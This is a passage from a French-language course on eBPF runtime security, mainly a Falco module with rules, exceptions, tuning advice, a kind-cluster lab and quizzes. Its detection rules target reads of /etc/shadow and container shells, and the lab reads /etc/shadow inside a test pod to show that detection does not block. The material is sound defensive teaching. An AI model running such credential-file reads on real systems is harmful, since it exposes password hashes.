### Étape 5 — Mesurer la latence d'ordonnancement avant/après charge CPU

```bash
sudo /usr/share/bcc/tools/runqlat -m 5 1 > /tmp/lab-runqlat-idle.txt 2>&1
for i in $(seq 1 "$(nproc)"); do yes > /dev/null & done
YES_PIDS=$(jobs -p)
sudo /usr/share/bcc/tools/runqlat -m 5 1 > /tmp/lab-runqlat-stress.txt 2>&1
kill $YES_PIDS 2>/dev/null || true
echo "--- IDLE ---"; cat /tmp/lab-runqlat-idle.txt
echo "--- STRESS ---"; cat /tmp/lab-runqlat-stress.txt
```

- `runqlat -m 5 1` échantillonne pendant 5 secondes et affiche un histogramme en millisecondes de l'attente dans la file d'ordonnancement.
- Attendu : la médiane et la queue (p99) augmentent nettement sous charge (`yes` occupe tous les CPU). L'histogramme sous charge montre des paquets décalés vers la droite ; l'idle reste concentré près de zéro.
- Piège : dans une VM avec beaucoup de vCPU ou un ordonnanceur très peu chargé, l'effet peut être faible ; vérifiez `nproc` et adaptez le nombre de processus `yes`. `runqlat` mesure la pression d'ordonnancement, pas la latence réseau ni la latence disque.
- Nettoyage immédiat des processus de charge : `pkill -f '^yes$'` si des processus traînent, puis vérifiez avec `pgrep -a yes`.

### Étape 6 — Nettoyage et critères de réussite

```bash
kill "$HTTP_PID" 2>/dev/null || true
pkill -f '^yes$' 2>/dev/null || true
pgrep -a bpftrace || echo "aucun bpftrace restant"
rm -f /tmp/lab-open.py /tmp/lab-http.log /tmp/lab-strace.log /tmp/lab-tcp.out \
      /tmp/lab-runqlat-idle.txt /tmp/lab-runqlat-stress.txt
```

Critères de réussite : comptes `strace`/`bpftrace` cohérents autour de 1 000, comparaison de durée documentée, PID corrélé à un cgroup, connexion `curl` observée avec destination, preuve négative sans trafic, histogrammes `runqlat` idle/stress comparés et interprétés, aucun processus de charge ni outil résiduel. `tcpconnect` et `curl` ont pu échouer si le port était occupé : documentez l'écart plutôt que de masquer la sortie.

## 2.7 Quiz

1. Pourquoi une métrique eBPF ne doit-elle pas utiliser `pid` comme label principal ?
2. Dans quel cas Hubble est-il plus pertinent que `opensnoop`, et dans quel cas ne voit-il rien d'utile ?
3. Un événement `tcp_connect` apparaît alors que le serveur est arrêté. Que prouve-t-il exactement ?
4. Pourquoi `strace` est-il plus coûteux que `bpftrace` avec un compteur noyau sur une boucle d'appels système ?
5. Quelles précautions prenez-vous pour corréler une alerte runtime avec un pod et une requête applicative ?

<details><summary>Réponses</summary>

1. Parce que `pid` est à très forte cardinalité et change à chaque exécution : le nombre de séries explose, le stockage et les requêtes deviennent coûteux, et les données sont difficilement exploitables. On agrège par service, conteneur, image ou code de retour, et on garde le PID comme champ d'événement ou de log pour l'investigation.
2. Hubble est pertinent pour les flux réseau du datapath Cilium : identités des pods, ports, verdicts de politique, DNS et L7 selon configuration. Il ne voit ni les appels système, ni les ouvertures de fichiers, ni les exécutions de processus ; pour ces signaux, il faut `opensnoop`/`execsnoop`, Falco ou Tetragon.
3. Il prouve qu'un processus a appelé `tcp_connect`, donc qu'une tentative de connexion a eu lieu vers la destination observée. Il ne prouve pas que le serveur a répondu ni que la connexion a réussi ; il faut corréler avec le code retour de `connect` (`sys_exit_connect`) ou les événements applicatifs.
4. `strace` repose sur `ptrace` : à chaque entrée/sortie d'appel système, le processus suivi est arrêté, le noyau notifie le traceur, qui reprend ensuite le processus. Ce stop/reprise et les allers-retours entre noyaux et espace utilisateur coûtent cher. Le compteur eBPF s'exécute dans le noyau sans arrêter le processus et n'envoie qu'un résumé.
5. On utilise le PID hôte et le cgroup v2 pour retrouver l'identifiant de conteneur puis le pod et le service ; on tient compte du namespace PID ; on horodate avec une source comparable (monotonic pour les délais, wall clock pour les logs) ; on corrèle par fenêtre temporelle et éventuellement par métadonnées L7 (Hubble) ou identifiant applicatif lu par uprobe, sans supposer que le `traceparent` est visible dans un tracepoint générique. On documente enfin les événements perdus et la rétention.

</details>

# Module 3 — Détection comportementale avec Falco

## 3.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Avoir compris le module 1 (hooks, maps, ring buffer, privilèges) et savoir lire un événement d'appel système. Pour le TP : `kind`, `kubectl`, `helm`, un hôte Linux avec noyau ≥ 5.8, BTF et conteneur runtime (`docker` ou `podman` pour kind). Aucune connaissance préalable de la syntaxe Falco n'est nécessaire ; les notions de règle, macro, liste et exception sont définies ci-dessous.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Falco** | Moteur de détection comportementale runtime : capture des événements noyau, enrichissement (processus, conteneurs, Kubernetes), évaluation de règles et émission d'alertes. | Falco **détecte** et alerte ; il ne bloque pas l'action par défaut. Le blocage demande un autre mécanisme (Talon, admission, Tetragon, politique réseau). |
| **Driver / probe** | Composant qui collecte les événements noyau : `modern_ebpf` (sonde eBPF CO-RE intégrée au binaire), `kmod` (module noyau), ou `auto` (sélection au démarrage). | Le driver n'est pas la règle de détection : un mauvais driver donne des événements manquants ou un pod qui ne démarre pas, pas un faux positif de règle. |
| **Sonde eBPF moderne** | Programme eBPF compilé CO-RE, intégré à Falco, attaché aux tracepoints syscall et utilisant un ring buffer ; requiert BTF et un noyau suffisamment récent. | Ce n'est pas l'ancienne sonde eBPF compilée sur l'hôte avec les en-têtes du noyau ; cette dernière a été retirée des versions récentes. |
| **Règle** | Objet YAML avec `rule`, `condition`, `output`, `priority`, `desc`, éventuellement `tags`, `exceptions`, `enabled`. | Le nom de règle doit être unique ; une règle désactivée ou une exception trop large peut masquer une détection sans supprimer le risque. |
| **Macro** | Snippet de condition nommé et réutilisable, par exemple `spawned_process`, `container`, `open_read`. | Les macros par défaut ne existent que si le ruleset par défaut est chargé ; une macro maison mal testée peut exclure des événements inattendus. |
| **Liste** | Ensemble nommé de valeurs (`items`) utilisable dans une condition, par exemple des binaires ou des ports. | Les listes sont évaluées au chargement ; une liste trop large (`proc.name in (allowed_bins)`) affaiblit la détection. |
| **Priorité** | Niveau de sévérité de la règle : `emergency`, `alert`, `critical`, `error`, `warning`, `notice`, `informational`, `debug`. | Ce n'est pas un ordre d'exécution ; c'est un niveau de criticité pour le routage et, via `falco.priority`, un seuil de chargement des règles. |
| **Exception** | Bloc structuré qui ajoute une exclusion (`and not (...)`) à la condition d'une règle, avec `name`, `fields`, `comps`, `values`. | Une exception est un trou de détection documenté ; sans propriétaire, date de revue et valeurs étroites, elle devient une dette de sécurité invisible. |
| **Ring buffer / drops** | File noyau où la sonde moderne pousse les événements avant lecture par Falco ; si Falco est trop lent, des événements sont perdus. | Une absence d'alerte peut venir d'un drop, pas d'une activité propre ; surveillez les métriques et journaux de drops. |
| **Falcosidekick** | Routeur d'alertes qui reçoit les événements Falco et les envoie vers Slack, PagerDuty, Elastic, Loki, webhook, etc. | Ce n'est pas un moteur de détection ni un bloqueur ; il transporte et formate les alertes. |
| **Falco Talon** | Moteur de réponse qui applique des actions (labels, cordon, suppression de pod, etc.) à partir des alertes, selon des règles dédiées. | Une action de réponse automatisée doit être testée et limitée ; Talon n'est pas activé par défaut et n'est pas couvert par le TP. |

**Analogie.** Falco est un **poste de garde avec un classeur de règles** : la sonde eBPF est la ronde qui observe les portes et les appels ; le moteur de règles est le gardien qui compare ce qu'il voit aux règles (« un shell interactif dans un conteneur », « lecture de `/etc/shadow` par un processus non prévu ») ; les sorties sont les alertes envoyées au PC sécurité. Le gardien décrit l'infraction et appelle du renfort, mais il ne bloque pas physiquement la porte : c'est le rôle d'un serrurier (politique d'admission, Tetragon, Talon). Les **exceptions** sont les laissez-passer nominatifs : plus ils sont larges, plus ils laissent passer d'intrus.

**Enjeu hedge fund.** Falco est souvent le premier capteur runtime déployé sur Kubernetes parce qu'il apporte des dizaines de règles prêtes à l'emploi et une intégration SIEM rapide. Mais un hedge fund se distingue par trois exigences : **prouver** que l'événement détecté est réel (test positif et négatif), **maîtriser** les faux positifs qui épuisent les équipes, et **savoir** que l'alerte n'a pas arrêté l'attaquant. Un shell dans un conteneur de production ou une lecture de secret doit déclencher une alerte fiable, sans bloquer par erreur un processus de marché légitime, et avec une trace exploitable par l'équipe d'incident.

## 3.1 Architecture de Falco

```text
  Processus / conteneurs / hôte
        | appels système
        v
  +-----------------------------+        +-------------------------------+
  | Sonde noyau                 |        | Espace utilisateur Falco      |
  | modern_ebpf (CO-RE)         | ring   |  libscap / libsinsp           |
  |  ou kmod (module noyau)     |------->|  - lecture des événements     |
  |  tracepoints syscall        | buffer |  - table processus/threads    |
  +-----------------------------+        |  - enrichissement conteneurs  |
                                         |  - métadonnées Kubernetes     |
                                         |  - moteur de règles YAML      |
                                         |  - sorties (stdout, syslog,   |
                                         |    HTTP, gRPC, fichiers)      |
                                         +---------------+---------------+
                                                         |
                                                         v
                                          Falcosidekick / SIEM / Talon
                                          (routage, stockage, réponse)
```

Points structurants :

- **Séparation collecte / décision** : la sonde eBPF remonte des événements enrichis ; Falco les confronte aux règles en espace utilisateur. Une règle lourde (beaucoup de macros, expressions complexes) consomme du CPU côté Falco, pas dans le noyau ; à l'inverse, une sonde qui capture trop de syscalls remplit le buffer.
- **Probe moderne par défaut** : depuis Falco 0.38, la sonde `modern_ebpf` est le driver par défaut ; elle est compilée avec CO-RE et embarquée dans le binaire, donc pas de compilation de module ni d'en-têtes noyau à installer. Elle nécessite BTF et un noyau récent (généralement ≥ 5.8). Le driver `kmod` reste un repli de compatibilité ; la chart Helm récente propose `driver.kind=auto`, `modern_ebpf` ou `kmod`.
- **Ring buffer** : la sonde moderne écrit les événements dans un buffer noyau de type ring buffer (un buffer partagé, consommé par Falco). Le module noyau historique utilise un buffer partagé différent ; les deux exposent des compteurs de pertes. Dans les deux cas, le buffer n'est pas une archive : Falco doit consommer en continu.
- **Enrichissement** : Falco maintient une table des processus (PID, parent, lignes de commande, conteneur) et s'appuie sur des collecteurs pour les métadonnées de conteneurs (containerd, CRI-O, Docker, Podman) et, en option, un collecteur Kubernetes (`k8s-metacollector` + plugin `k8smeta`) pour les noms de pods, labels et namespaces. Sans ce collecteur, les champs de conteneur restent souvent disponibles, mais les champs Kubernetes riches peuvent être absents ou `N/A`.
- **Sorties** : stdout, syslog, fichier, HTTP, gRPC ; Falcosidekick se charge du routage vers les systèmes d'alertes. Falco expose aussi des métriques internes (webserver sur `:8765` selon configuration) pour suivre événements, règles et pertes.

> **En production / hedge fund**
> Le choix du driver doit être un prérequis de plateforme, pas une découverte en incident. Testez le chargement de la sonde sur chaque version de noyau de votre flotte (y compris les nœuds de trading et les clusters de gestion), documentez le driver actif et surveillez les drops. Sur un cluster kind, la sonde eBPF voit le noyau de l'hôte : le TP reproduit le mécanisme, pas les performances d'un nœud de production.

## 3.2 Règles, macros, listes, priorités et exceptions

Une règle Falco se lit comme une condition sur un événement enrichi :

```yaml
- rule: Read Sensitive File in Container Lab
  desc: Détecte la lecture de /etc/shadow par un processus conteneurisé
  condition: >
    evt.type in (open, openat, openat2)
    and evt.is_open_read=true
    and fd.name=/etc/shadow
    and container
  output: >
    Sensitive file read (user=%user.name process=%proc.name
    cmdline=%proc.cmdline file=%fd.name container=%container.name
    image=%container.image.repository)
  priority: WARNING
  tags: [filesystem, mitre_credential_access]
  exceptions:
    - name: trusted_reader
      fields: [proc.name, container.name]
      comps: [=, =]
      values:
        - [legit-cat, lab-falco]
```

**Lecture pas à pas** :

- `rule` : identifiant unique, visible dans l'alerte et les filtres. Évitez les doublons avec les règles par défaut.
- `condition` : `evt.type in (open, openat, openat2)` couvre les trois variantes d'ouverture ; `evt.is_open_read=true` ne garde que les ouvertures en lecture ; `fd.name=/etc/shadow` cible le chemin résolu ; `container` est une macro qui vérifie que l'événement appartient à un conteneur (et pas à l'hôte). Sans `container`, l'alerte se déclencherait aussi sur les lectures légitimes de l'hôte.
- `output` : champs `%...` extraits de l'événement. `user.name` est l'utilisateur, `proc.name` le nom court du processus, `proc.cmdline` la ligne de commande, `container.name` le nom du conteneur, `container.image.repository` le dépôt d'image. Ne mettez pas de secrets dans `output` ; les lignes de commande peuvent en contenir.
- `priority` : `WARNING` place l'alerte au-dessus de `NOTICE` ; le niveau doit refléter l'impact, pas l'envie de rendre la règle visible.
- `tags` : utiles pour le routage et la cartographie MITRE ; ils ne filtrent pas l'événement.
- `exceptions` : le bloc `trusted_reader` ajoute implicitement `and not ((proc.name=legit-cat and container.name=lab-falco))`. Les `fields`, `comps` et chaque tuple de `values` sont associés positionnellement. Ici l'exception est étroite : un seul couple processus/conteneur. Sans `values` dans une première définition, une autre règle locale peut les fournir via un `override` ; c'est la mécanique utilisée pour surcharger les règles par défaut sans les copier.

**Macros et listes** : une macro factorise une condition (`spawned_process`, `container`, `open_read`) ; une liste nomme des valeurs (`shell_binaries`, `sensitive_files`). Exemple autonome :

```yaml
- list: lab_shell_binaries
  items: [bash, sh, dash, zsh, ksh]

- macro: lab_container_shell
  condition: container and spawned_process and proc.name in (lab_shell_binaries) and proc.tty != 0

- rule: Interactive Shell in Container Lab
  desc: Shell interactif dans un conteneur de laboratoire
  condition: lab_container_shell
  output: Shell in container (user=%user.name process=%proc.name cmdline=%proc.cmdline container=%container.name image=%container.image.repository)
  priority: NOTICE
  tags: [container, shell, mitre_execution]
```

La condition `proc.tty != 0` est essentielle pour distinguer un shell attaché à un terminal (`kubectl exec -it`) d'un shell lancé sans TTY par un processus applicatif. Selon les versions, le ruleset par défaut contient déjà une règle proche (« Terminal shell in container ») ; ne dupliquez pas son nom, utilisez votre nom pour le lab.

**Priorités** :

| Priorité | Sévérité | Usage typique |
|---|---|---|
| `EMERGENCY` | Maximale | Compromission active, action destructrice critique |
| `ALERT` | Très haute | Intrusion ou exfiltration en cours |
| `CRITICAL` | Haute | Élévation de privilèges, évasion confirmée |
| `ERROR` | Moyenne-haute | Comportement interdit mais impact limité |
| `WARNING` | Moyenne | Lecture de fichier sensible, changement suspect |
| `NOTICE` | Faible-moyenne | Shell interactif, événement anormal non critique |
| `INFORMATIONAL` | Faible | Information de contexte |
| `DEBUG` | Très faible | Diagnostic, à ne pas router vers une astreinte |

Le réglage `falco.priority` dans `falco.yaml` fixe le **niveau minimum de règle chargée** : avec `priority: notice`, les règles `informational` et `debug` ne sont pas chargées. Vérifiez ce que vous perdez avant de baisser le seuil pour réduire le bruit ; il est souvent préférable de garder les règles et de filtrer/routage les alertes en aval.

**Bonnes pratiques d'exception** :

- Un nom d'exception décrit une **raison** (`backup_legit_read`, `rotation_vault`), pas un processus isolé (`not_noisy`).
- Combinez au moins deux champs stables (`proc.name`, `proc.pname`, `proc.cmdline`, `container.image.repository`, `fd.name`) ; évitez de dépendre de `container.id` ou d'un PID volatils.
- Préférez `comps: [=, =]` ou `[startswith, =]` à un `not proc.name in (...)` global dans la condition.
- Datez et attribuez chaque exception ; ajoutez un test négatif qui vérifie que l'exception ne masque pas un autre processus.
- Après un changement de règles, exécutez les tests avant déploiement ; selon la version, `falco --validate <fichier>` vérifie la syntaxe.

> **Erreur de débutant**
> Désactiver une règle (`enabled: false`) ou ajouter `proc.name != cat` dès le premier faux positif. Vous venez de créer un angle mort permanent. Analysez d'abord le contexte (image, chemin, parent, namespace), ajoutez une exception étroite et testez qu'un processus voisin continue de déclencher. Le bruit se traite par la donnée (filtrage, agrégation, routage), pas par la suppression de la détection.

## 3.3 Tuning, faux positifs et intégration des alertes

**Boucle de tuning** :

1. **Collecter** : activez les règles, laissez tourner sur un périmètre représentatif (lab, préproduction, un namespace de production peu critique) pendant plusieurs jours, sans astreinte.
2. **Mesurer** : comptez les alertes par règle, par image et par processus ; identifiez les règles qui produisent 90 % du bruit et les processus légitimes derrière.
3. **Comprendre** : pour chaque faux positif, observez `proc.pname` (le parent), `proc.cmdline`, `fd.name`, le conteneur et le moment. Un `cat` lancé par un script de sauvegarde n'a pas le même sens qu'un `cat` lancé par un shell interactif.
4. **Réduire** : affinez la condition (chemin exact, utilisateur, image) ou ajoutez une exception étroite et nommée. Si la règle est générique et inévitable, déplacez le tri vers le routage (priorité, dédoublonnage, regroupement).
5. **Prouver** : test positif (le comportement interdit alerte encore), test négatif (le cas légitime n'alerte plus), test voisin (un processus similaire non excepté alerte toujours).
6. **Réviser** : les images, chemins et processus changent ; une exception sans revue périodique devient un trou.

**Coût et pertes** : la sonde moderne remonte les appels système utilisés par les règles chargées ; activer toutes les règles ou `base_syscalls.all` augmente le nombre de syscalls tracés et le CPU. Surveillez les drops (`syscall_event_drops` dans la configuration et journaux/métriques de Falco). Si des drops apparaissent, réduisez le périmètre (règles, namespaces), augmentez la prudence sur les règles très fréquentes, vérifiez que Falco n'est pas étranglé en CPU ou que la sortie stdout n'est pas bloquée. Ne déployez pas Falco avec `stdout` dans un pod dont le log collecteur est lent sans mesurer les pertes.

**Intégration** : en production, activez `json_output: true` pour des événements structurés, routez via Falcosidekick vers le SIEM et l'outil d'astreinte, et utilisez `falco.priority`/règles de routage pour distinguer :
- les alertes critiques (shell interactif en production hors maintenance, accès à `/etc/shadow`, montage de volume sensible, exécution de binaire depuis `/tmp`) → notification immédiate ;
- les alertes de contexte → tableau de bord et revue quotidienne ;
- les événements de conformité → stockage à rétention contrôlée, accès restreint.

Points de vigilance sur les données : les lignes de commande, chemins et arguments peuvent contenir des jetons ou des données client ; minimisez les champs exportés, appliquez une rétention courte et un contrôle d'accès. `Falcosidekick` et le webhook doivent être authentifiés et ne pas devenir un point d'exfiltration.

**Ce que Falco ne fait pas** : il n'empêche pas la lecture de `/etc/shadow`, il ne supprime pas un pod, il ne bloque pas une connexion. Une alerte est une **preuve d'observation** ; la réponse peut être humaine (SOC) ou automatisée via Talon/Tetragon/politique réseau. Le module 4 montre l'enforcement dans le noyau avec Tetragon, et le TP 3 prouve explicitement que l'action détectée réussit malgré l'alerte.

> **À savoir expliquer**
> Pourquoi une règle Falco qui alerte ne bloque pas l'action, comment distinguer une règle trop large d'une exception légitime, et comment prouver les deux avec un test positif, un test négatif et un test voisin. Savoir dire ce qui relève de la détection (Falco) et ce qui relève de l'enforcement (Talon, Tetragon, LSM, politique réseau).

## 3.4 TP 3 — Falco sur kind, shell dans un conteneur, règle et exception

**Objectif** : déployer Falco avec la sonde eBPF moderne sur un cluster kind, détecter un shell interactif dans un conteneur, écrire une règle personnalisée de lecture de fichier sensible, ajouter une exception légitime étroite, prouver que Falco n'a pas bloqué l'action, et nettoyer.

**Prérequis** : `kind`, `kubectl`, `helm`, `docker` ou `podman` fonctionnel, hôte Linux avec noyau ≥ 5.8 et BTF (`/sys/kernel/btf/vmlinux`), 4 Go de RAM libres pour kind + Falco. Vérifiez `kind --version`, `helm version`, `kubectl version --client`, `test -r /sys/kernel/btf/vmlinux && echo BTF_OK`. Le cluster kind peut démarrer en 1 nœud (suffisant). Utilisez une chart Falco récente (par exemple 9.x pour Falco 0.45, ou la dernière disponible) ; les noms de valeurs `driver.kind`, `customRules` et `tty` sont ceux de la chart ; vérifiez avec `helm show values falcosecurity/falco | head -50`.

### Étape 1 — Créer le cluster et installer Falco avec une règle custom

```bash
kind create cluster --name lab-falco
kubectl cluster-info --context kind-lab-falco

cat > /tmp/lab-falco-values.yaml <<'YAML'
driver:
  kind: modern_ebpf
tty: true
falco:
  json_output: false
  priority: debug
customRules:
  lab-rules.yaml: |-
    - rule: Read Sensitive File in Container Lab
      desc: Détecte la lecture de /etc/shadow par un processus conteneurisé
      condition: >
        evt.type in (open, openat, openat2)
        and evt.is_open_read=true
        and fd.name=/etc/shadow
        and container
      output: >
        Sensitive file read (user=%user.name process=%proc.name
        cmdline=%proc.cmdline file=%fd.name container=%container.name
        image=%container.image.repository)
      priority: WARNING
      tags: [filesystem, mitre_credential_access]
      exceptions:
        - name: trusted_reader
          fields: [proc.name, container.name]
          comps: [=, =]
          values:
            - [legit-cat, lab-falco]
YAML

helm repo add falcosecurity https://falcosecurity.github.io/charts
helm repo update
helm install falco falcosecurity/falco -n falco --create-namespace -f /tmp/lab-falco-values.yaml
kubectl -n falco rollout status ds/falco --timeout=180s
```

**Lecture pas à pas** :

- `driver.kind: modern_ebpf` force la sonde eBPF moderne ; si le nœud kind expose BTF et un noyau récent, le pod démarre sans module noyau. Si le pod échoue avec une erreur de driver, vérifiez le noyau/BTF de l'hôte et la compatibilité de la version de Falco ; en dernier recours seulement, `driver.kind=auto` ou `kmod` avec en-têtes.
- `tty: true` force des journaux non bufferisés pour le TP ; ce n'est pas nécessaire pour que Falco détecte.
- `falco.json_output: false` garde des lignes lisibles ; en production, passez à `true` pour le SIEM.
- `falco.priority: debug` charge toutes les règles (utile en lab). En production, choisissez consciemment.
- `customRules` crée un ConfigMap monté dans `/etc/falco/rules.d/` ; Falco charge les fichiers de ce répertoire. La règle est donc chargée en plus du ruleset par défaut.
- Vérifiez le chargement :

```bash
kubectl -n falco get pods -o wide
kubectl -n falco logs ds/falco -c falco --tail=80 | grep -iE 'modern|driver|loading rules|lab-rules' || true
```

Attendu : pod `Running`, mention de la sonde eBPF moderne ou du driver effectif, et chargement de `lab-rules.yaml`. Si les journaux sont déjà passés, `kubectl -n falco logs ds/falco -c falco | head -100` ou un redémarrage contrôlé du pod permet de relire le démarrage.

### Étape 2 — Lancer le flux d'alertes dans un terminal

```bash
kubectl -n falco logs -f -l app.kubernetes.io/name=falco -c falco
```

Laissez ce terminal ouvert : les alertes apparaissent en continu. Si le sélecteur de labels diffère selon la chart, récupérez le nom du pod avec `kubectl -n falco get pods` et utilisez `kubectl -n falco logs -f <pod> -c falco`.

### Étape 3 — Shell interactif dans un conteneur

Dans un second terminal :

```bash
kubectl run lab-falco --image=debian:12-slim --restart=Never --command -- sleep 3600
kubectl wait --for=condition=Ready pod/lab-falco --timeout=120s
kubectl exec -it lab-falco -- /bin/sh
# dans le shell : id; cat /etc/hostname; exit
```

- `kubectl exec -it` alloue un TTY ; la règle par défaut « Terminal shell in container » attend un shell avec `proc.tty != 0`. Vous devez voir une alerte de priorité `Notice` mentionnant `container=lab-falco` et le shell (`sh`).
- Selon la version du ruleset, le nom exact ou la condition peut varier légèrement ; repérez la règle déclenchée et notez son nom et ses champs.
- Test négatif associé : `kubectl exec lab-falco -- /bin/sh -c 'id'` (sans `-t`) ne doit pas déclencher cette règle, car il n'y a pas de terminal attaché. Si elle se déclenche, vérifiez la condition de la règle de votre version avant de conclure.

### Étape 4 — Règle personnalisée et preuve de non-blocage

```bash
kubectl exec lab-falco -- cat /etc/shadow
echo "exit_code=$?"
```

- Attendu terminal d'alertes : alerte `Read Sensitive File in Container Lab`, priorité `WARNING`, avec `process=cat`, `file=/etc/shadow`, `container=lab-falco`. Le contenu de `/etc/shadow` s'affiche et `exit_code=0` : **Falco a détecté mais n'a pas bloqué**. L'action a réussi, l'alerte est une preuve d'observation.
- Test négatif : `kubectl exec lab-falco -- cat /etc/hostname` ne doit pas déclencher la règle custom (le chemin ne correspond pas).

### Étape 5 — Exception légitime étroite

```bash
kubectl exec lab-falco -- cp /bin/cat /tmp/legit-cat
kubectl exec lab-falco -- /tmp/legit-cat /etc/shadow >/dev/null
echo "legit_exit=$?"
kubectl exec lab-falco -- cat /etc/shadow >/dev/null
```

- Le binaire copié s'appelle `legit-cat` ; `proc.name` vaut `legit-cat` et `container.name` vaut `lab-falco`. L'exception `trusted_reader` doit empêcher l'alerte custom lors de l'exécution de `/tmp/legit-cat`.
- Le `cat` standard dans le même conteneur doit **toujours** déclencher l'alerte : l'exception est étroite et ne masque pas le binaire habituel. C'est le test « voisin » qui prouve que l'exception n'est pas trop large.
- Piège : les règles par défaut peuvent aussi alerter sur `/etc/shadow` (par exemple « Read sensitive file untrusted ») ; filtrez le terminal sur `Read Sensitive File in Container Lab` pour évaluer votre règle.

### Étape 6 — Nettoyage et critères de réussite

```bash
kubectl delete pod lab-falco --ignore-not-found
helm uninstall falco -n falco
kubectl delete namespace falco --ignore-not-found
kind delete cluster --name lab-falco
rm -f /tmp/lab-falco-values.yaml
```

Critères de réussite : Falco tourne avec la sonde eBPF moderne ; alerte de shell interactif observée et test sans TTY négatif ; alerte custom sur lecture de `/etc/shadow` observée ; commande réussie malgré l'alerte (`exit_code=0`) ; exception `legit-cat` supprime l'alerte custom sans supprimer l'alerte pour `cat` standard ; test négatif sur un fichier non sensible ; cluster et release supprimés. Si la sonde moderne ne démarre pas sur votre VM, documentez l'erreur exacte et ne considérez pas le TP comme validé avec un autre driver sans l'indiquer.

## 3.5 Quiz

1. Quelle est la différence entre la sonde eBPF moderne et le module noyau dans Falco, et laquelle choisir sur un noyau récent ?
2. Pourquoi une alerte Falco ne constitue-t-elle pas un blocage, et comment le prouver dans le TP ?
3. À quoi sert `evt.is_open_read=true` et `container` dans la règle de lecture de `/etc/shadow` ?
4. Comment une exception doit-elle être écrite pour ne pas créer un angle mort trop large ?
5. Que faire si aucune alerte n'apparaît alors que l'action a été exécutée ?

<details><summary>Réponses</summary>

1. La sonde `modern_ebpf` est compilée CO-RE et intégrée au binaire Falco ; elle utilise BTF, un ring buffer et ne nécessite ni en-têtes noyau ni compilation de module. Le `kmod` est un module noyau plus compatible avec les vieux noyaux mais demande des en-têtes et une compilation/installation. Sur un noyau récent avec BTF, `modern_ebpf` (ou `auto`) est le choix par défaut et le plus simple.
2. Falco évalue des règles en espace utilisateur et émet des alertes ; il n'intercepte pas la décision noyau pour l'annuler. Dans le TP, `cat /etc/shadow` renvoie le contenu et un code de sortie `0` tout en déclenchant l'alerte. Le blocage demande un hook d'action (LSM, XDP/tc, Tetragon `Sigkill`/`Override`) ou un mécanisme de réponse automatisé testé comme Talon.
3. `evt.is_open_read=true` restreint aux ouvertures en lecture (pas les écritures) et `container` restreint aux processus dans un conteneur, évitant de déclencher sur les lectures légitimes de l'hôte. Le filtre `fd.name=/etc/shadow` et le type d'événement complètent le ciblage ; l'exception doit rester étroite.
4. Elle doit avoir un nom explicite, des champs stables et combinés (par exemple `proc.name` + `container.name` + idéalement l'image ou le parent), des opérateurs précis (`=`, `startswith`), des valeurs minimales, un propriétaire et une date de revue. Il faut la tester avec un cas positif (le cas excepté ne déclenche plus) et un cas voisin (un processus similaire déclenche toujours).
5. Vérifier dans l'ordre : que l'action correspond bien à la condition (pas de mauvaise version de syscall, chemin résolu, TTY), que la règle est chargée et active, que Falco tourne et voit les événements (driver, BTF, privilèges), que le niveau `falco.priority` ne filtre pas la règle, qu'il n'y a pas de drops ou de buffer bloqué, et que les journaux/sorties sont bien suivis (bon pod, bon conteneur, bon flux). Un test négatif et une vérification du chargement des règles éliminent la plupart des causes.

</details>

# Module 4 — Tetragon : traçage, politiques et enforcement

## 4.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Avoir lu les modules 1 et 2 (hooks, CO-RE/BTF, ring buffer, événements) et savoir utiliser `kubectl`, `helm` et `kind`. Pour le TP : un noyau Linux ≥ 5.3 (5.15 ou plus recommandé pour les programmes larges et les hooks LSM), BTF, 4 Go de RAM libres et un cluster kind à un nœud. Les notions de `TracingPolicy`, sélecteur et action sont définies ci-dessous.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Tetragon** | Agent eBPF de Cilium pour l'observabilité et l'enforcement runtime : il attache des programmes à des hooks noyau et les pilote par des objets Kubernetes `TracingPolicy`. | Ce n'est pas un moteur de règles textuel comme Falco : la logique de sélection est déclarée dans des CRD et exécutée dans le noyau. |
| **Agent Tetragon** | DaemonSet dans `kube-system` contenant le démon `tetragon`, l'agent charge les politiques, collecte les événements, les enrichit avec les métadonnées Kubernetes et les expose via gRPC, journaux et métriques. | Un agent privilégié sur chaque nœud : une politique trop large peut affecter tout l'hôte, pas seulement un pod. |
| **TracingPolicy** | Objet `cilium.io/v1alpha1` décrivant des hooks (kprobes, tracepoints, LSM, uprobes), des filtres et des actions. | Cluster-scoped par défaut ; `TracingPolicyNamespaced` limite aux pods d'un namespace, mais pas à un pod précis sans sélecteur. |
| **TracingPolicyNamespaced** | Variante limitée à un namespace Kubernetes : l'agent n'applique la politique qu'aux workloads de ce namespace. | Ne protège pas les processus hôte hors namespace ; vérifiez le comportement de la version installée. |
| **Kprobe** | Sonde sur une fonction noyau identifiée par son symbole (`sys_execve`, `tcp_connect`, `security_file_permission`). | Le nom et la signature varient selon l'architecture et le noyau ; un kprobe sur une fonction chaude coûte cher. |
| **LSM hook** | Point de décision de sécurité, par exemple `bprm_check_security` ou `file_open`, utilisable en `fmod_ret` pour refuser une opération. | Nécessite `CONFIG_BPF_LSM` et `lsm=...,bpf` ; tous les hooks ne sont pas remplaçables et la sémantique de retour diffère d'un kprobe. |
| **Sélecteur** | Bloc `matchArgs`, `matchBinaries`, `matchPIDs`, `matchNamespaces`, `matchCapabilities`, `matchWorkloads`, etc., évalué dans le noyau pour filtrer et déclencher une action. | Les sélecteurs d'un même hook sont des OR court-circuités ; tous les filtres d'un même sélecteur sont des AND. Un sélecteur sans filtre matche tout. |
| **Action** | Effet appliqué quand le sélecteur matche : `Post` (observer), `NoPost`, `Sigkill`, `Signal`, `Override`, etc. | `Post` n'empêche rien ; `Sigkill`/`Signal` n'annulent pas forcément une opération déjà en cours ; `Override` dépend du noyau et de la fonction. |
| **Événement** | Message structuré : `process_exec`, `process_exit`, `process_kprobe`, `process_lsm`, `process_tracepoint`, etc., avec processus, parent, arguments, pod et horodatage. | Un événement `process_kprobe` n'est pas une alerte de politique : il faut lire `function`, `args` et `action` ; le format évolue selon la version. |
| **`tetra`** | CLI de lecture des événements et d'administration des politiques, souvent exécutée dans le conteneur `tetragon` ou depuis le poste. | `tetra getevents` lit le flux d'événements du démon local ; ce n'est pas une base de données historique. |
| **Kubernetes awareness** | Enrichissement des événements avec namespace, pod, conteneur, labels ; filtrage par `podSelector`/`matchWorkloads` ; politiques par namespace. | Les métadonnées dépendent du runtime et de la visibilité cgroup/container ; un processus hôte n'a pas de pod, et un pod recréé change d'identifiant. |

